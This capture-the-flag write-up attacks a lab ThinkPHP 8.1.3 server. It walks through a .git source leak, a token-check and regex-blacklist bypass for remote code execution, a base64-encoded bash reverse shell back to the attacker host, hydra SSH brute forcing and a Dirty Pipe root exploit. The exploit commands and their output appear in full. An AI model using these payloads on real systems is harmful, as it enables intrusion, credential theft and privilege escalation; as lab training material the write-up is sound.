# 🏴 CTF Writeup — ThinkPHP 8.1.3 / Dirty Pipe

**Target:** `192.168.56.114`
**Flags:** `flag{user-eecho123456789}` (user) + `flag{root-88773645}` (root)

---

## 1. Reconnaissance

### 1.1 Host Discovery

`netdiscover` on `192.168.56.0/24`:

| IP | MAC | Vendor |
|----|-----|--------|
| 192.168.56.1 | 0a:00:27:00:00:0a | VirtualBox gateway |
| 192.168.56.100 | 08:00:27:d9:76:b8 | Kali |
| **192.168.56.114** | 08:00:27:ad:cf:7a | **Target** |

### 1.2 Nmap (full scan)

```
22/tcp   open  ssh   OpenSSH 8.4p1 Debian 5+deb11u3
8080/tcp open  http  Apache httpd 2.4.62 (Debian)
```

**Findings:**
- `http-git`: **`.git/` is exposed** → source code leak
- `http-methods`: **PUT / DELETE allowed** (tested later — no luck, `.htaccess` is empty)
- `http-title: Thinkphp5` — **decoy title**, real version revealed later
- `PHPSESSID` cookie without `httponly` flag — minor, session manipulation possible

---

### 1.3 First look at the website

Port 8080 serves a "neon cyberpunk" landing page:

![alt text](image.png)
> *The "提示" (hint) button → "不是你正信啊" (roughly "doesn't matter"); the "作者" (author) button → author's GitHub link.*

Any bogus URL (e.g. `?s=index/\think\app/invokefunction&...`) returns **"差一点差一点"** ("almost-almost") — not coming from the framework itself, but from a custom `Error` controller. Discovered later: `Error::miss`.

---

## 2. Foothold via `.git` leak

### 2.1 Dump the repo

```bash
git-dumper http://192.168.56.114:8080/.git/ /tmp/tp-target
cd /tmp/tp-target && git log --all --oneline
# e108a94 (HEAD -> main, origin/main) 1
```

### 2.2 Application structure

```
app/
├── admin/                ← admin app (mapped via app_map)
│   ├── controller/Admin.php
│   └── route/app.php
├── index/controller/     ← public side
│   ├── Index.php   ← homepage
│   ├── Error.php   ← "差一点差一点"
│   ├── Token.php   ← TOKEN ISSUER
│   └── Tk.php, Cap.php, ...
├── middleware/
│   ├── Check.php   ← global blacklist
│   └── Check1.php  ← session check for Admin
├── common.php
└── Request.php
```

### 2.3 Key configs

**`config/app.php` — `app_map`:**
```php
'app_map' => ["think" => "admin"],   // URL /think/... → app "admin"
```
→ So **`?s=think/...`** routes into the admin app.

**`config/route.php`:**
```php
'empty_controller'   => 'Error',
'with_route'         => true,
'pathinfo_depr'      => '/',
```

**`public/.htaccess` = 0 bytes** — Apache does not rewrite URLs, everything goes through `?s=`. That's why `GET /shell.php` → 404 and `PUT /test.txt` → 404.

**Framework version — from error page footer:**
```html
<span>V8.1.3</span>  ← ThinkPHP 8.1.3, not 5.x!!
```
From this moment, all classic 5.x `invokefunction` exploits are ruled out.

---

## 3. Vulnerability chain → RCE

### 3.1 Backdoor `call_user_func` in Admin

```php
// app/admin/controller/Admin.php
namespace app\admin\controller;

use app\BaseController;
use app\middleware\Check1;

class Admin extends BaseController
{
    protected $middleware = ["Check1"];

    public function hello($a, $b)
    {
        call_user_func($b, $a);   // ← direct RCE
    }
}
```
→ **`?s=think/Admin/hello&a=<cmd>&b=<func>`** = `call_user_func(<func>, <cmd>)`.

The controller is protected by **middleware `Check1`**:

```php
// app/middleware/Check1.php
if (Session::get("sb") == Session::get("token")
    && !empty(Session::get("sb"))
    && !empty(Session::get("token")))
{
    return $next($request);
}
return response("虽然我是新手,但是懂的一点token验证什么的");
```
> **"I'm a newbie, but I know a bit about token verification"**

### 3.2 Getting a valid session — `Token::token`

```php
// app/index/controller/Token.php
if (input("post.sb") == "admin") {
    $sb = $this->request->buildToken("token", "sha1");  // → Session['token']
    Session::set("sb", $sb);                            // → Session['sb']
    $message = "获取成功: " . $sb;
}
```
**POST `sb=admin`** sets **both `sb` and `token`** in one session in a single request!  
The check `Session['sb'] == Session['token']` is automatically satisfied. No token guessing needed 🎯

### 3.3 Global blacklist — `Check`

```php
// app/middleware/Check.php
$pattern = '/\b(eval|exec|system|shell_exec|popen|proc_open|assert|base64_decode|file_get_contents|phpinfo)\b/i';
if (preg_match($pattern, request()->url())) {
    return Response("麻辣隔壁，就你这个菜逼样子还想当黑客");
}
```
**The regex scans the ENTIRE URL** (including `a=`, `b=`). So `b=system` dies instantly.

**Bypass:** use **`passthru`** — not in the list.

### 3.4 Full exploit

```bash
IP=192.168.56.114

# 1) Open a session with a valid token
curl -s -c /tmp/ckc "http://$IP:8080/index.php?s=index/Token/token" -d "sb=admin" -o /dev/null

# 2) RCE — passthru instead of system
curl -s -b /tmp/ckc "http://$IP:8080/index.php?s=think/Admin/hello&a=id&b=passthru"
```

**Response:**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

✅ **RCE as www-data obtained.**

---

## 4. Reverse shell & user flag

### 4.1 Listener + payload

```bash
# T1 — Kali:
rlwrap nc -lvnp 4445

# T2 — Kali:
IP=192.168.56.114; KALI=192.168.56.101
curl -s -c /tmp/ckc "http://$IP:8080/index.php?s=index/Token/token" -d "sb=admin" -o /dev/null

payload="bash -c 'bash -i >& /dev/tcp/${KALI}/4445 0>&1' &"
b64=$(printf '%s' "$payload" | base64 -w0)     # b64 is only A-Za-z0-9+/= — clean vs blacklist
cmd="echo $b64 | base64 -d | bash"
enc=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$cmd")

curl -s -b /tmp/ckc "http://$IP:8080/index.php?s=think/Admin/hello&b=passthru&a=$enc"
```

### 4.2 Shell

```
Connection received on 192.168.56.114 38584
bash: cannot set terminal process group... (fine)
www-data@tpN:/var/www/tp8/public$
```

**Stabilize:**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg
export TERM=xterm
```

### 4.3 User flag

```bash
$ cd /home/welcome && cat user.txt
flag{user-eecho123456789}
```

---

## 5. Privilege escalation: Dirty Pipe (CVE-2022-0847)

### 5.1 Recon

```bash
$ uname -a
Linux tpN 5.8.0-050800-generic #202008022230 SMP Sun Aug 2 22:33:21 UTC 2020 x86_64
```

**Kernel `5.8.0`** — a textbook **Dirty Pipe (CVE-2022-0847)** target!

- Vulnerability: `5.8 → 5.16.10` (bug in `PIPE_BUF_FLAG_CAN_MERGE`, introduced by commit `f6dd975583bd`)
- Patched in: `5.16.11`, `5.15.25`, `5.10.102`
- Effect: **overwrite read-only files** (even SUID, even `/etc/passwd`) without write permission

Also found a wordlist and SSH password:

```bash
$ cat /home/welcome/.pwd        # 500 lines: 123456, password, admin@123, ... eecho
$ hydra -l welcome -P .pwd ssh://192.168.56.114
[22][ssh] host: 192.168.56.114   login: welcome   password: eecho
```

→ SSH: `welcome:eecho` (for convenience, but escalation is via Dirty Pipe).

### 5.2 Exploit

Compiled Max Kellermann's PoC (dirty-pipe.c from CM4all):

```bash
welcome@tpN:/tmp$ gcc exploit.c
welcome@tpN:/tmp$ ./a.out
Backing up /etc/passwd to /tmp/passwd.bak ...
Setting root password to "aaron"...
system() function call seems to have failed :(
```

> "`system() function call seems to have failed`" is the **final `print` AFTER `execv()`** — the exploit itself actually succeeded and **overwrote `/etc/passwd`**.

Verify:
```bash
$ head -1 /etc/passwd
root:$1$aaron$pIwpJwMMcozsUxAtRa85w.:0:0:test:/root:/bin/sh
```

Root password is now **`aaron`** (MD5-crypt `$1$`).

### 5.3 Getting root

```bash
$ su root
Password: aaron
# id
uid=0(root) gid=0(root) groups=0(root)

# cat /root/root.txt
flag{root-88773645}
```

🏁 **ROOT flag:**
```
flag{root-88773645}
```

---

## 6. Final flags

| Level | Path | Flag |
|-------|------|------|
| User | `/home/welcome/user.txt` | `flag{user-eecho123456789}` |
| Root | `/root/root.txt` | `flag{root-88773645}` |

---

## 7. Full kill chain

```
┌────────────────────────────────────────────────────────────────────┐
│ 1. .git leak       → dump source via git-dumper                    │
│ 2. Code review     → ThinkPHP 8.1.3, app_map: think→admin,          │
│                      Admin::hello($a,$b)=call_user_func($b,$a)     │
│ 3. Token bypass    → POST sb=admin to /index/Token/token            │
│                      (builds sb==token in a single session)        │
│ 4. Blacklist bypass→ passthru (not in regex) instead of system/eval │
│ 5. RCE             → /index.php?s=think/Admin/hello&a=…&b=passthru │
│ 6. Foothold        → reverse shell via /dev/tcp + base64            │
│ 7. User flag       → /home/welcome/user.txt                        │
│ 8. Kernel 5.8.0    → Dirty Pipe (CVE-2022-0847)                    │
│ 9. /etc/passwd ↓   → root password = aaron (MD5-crypt)             │
│ 10. su root        → /root/root.txt                                │
└────────────────────────────────────────────────────────────────────┘
```

---

## 8. Takeaways

- **Never trust the `<title>`** — "Thinkphp5" in the title, framework is actually **8.1.3**. Version is visible in `.git/composer.json` and the error page footer.
- **`.git` leak = jackpot.** Full source let us bypass both token validation and blacklist middleware without blind fuzzing.
- **Middleware `Check1` logic is so broken that the app itself "hands out" a valid session** — `Token::token` writes both `sb` and `token` into the same session. It's a feature-trap.
- **Regex blacklist `\b(...)\b` is weak:** `passthru` (as well as `readfile`, `show_source`, base64-encoded commands) bypasses it completely.
- **Empty `.htaccess`** — URL rewriting is off, so you have to hit `?s=` (for TP8 with `pathinfo_depr='/'`).
- **Kernel 5.8.0 + Debian 11 + gcc** = Dirty Pipe almost always works; the `/etc/passwd` method is the most reliable (SUID overwrite is less stable).
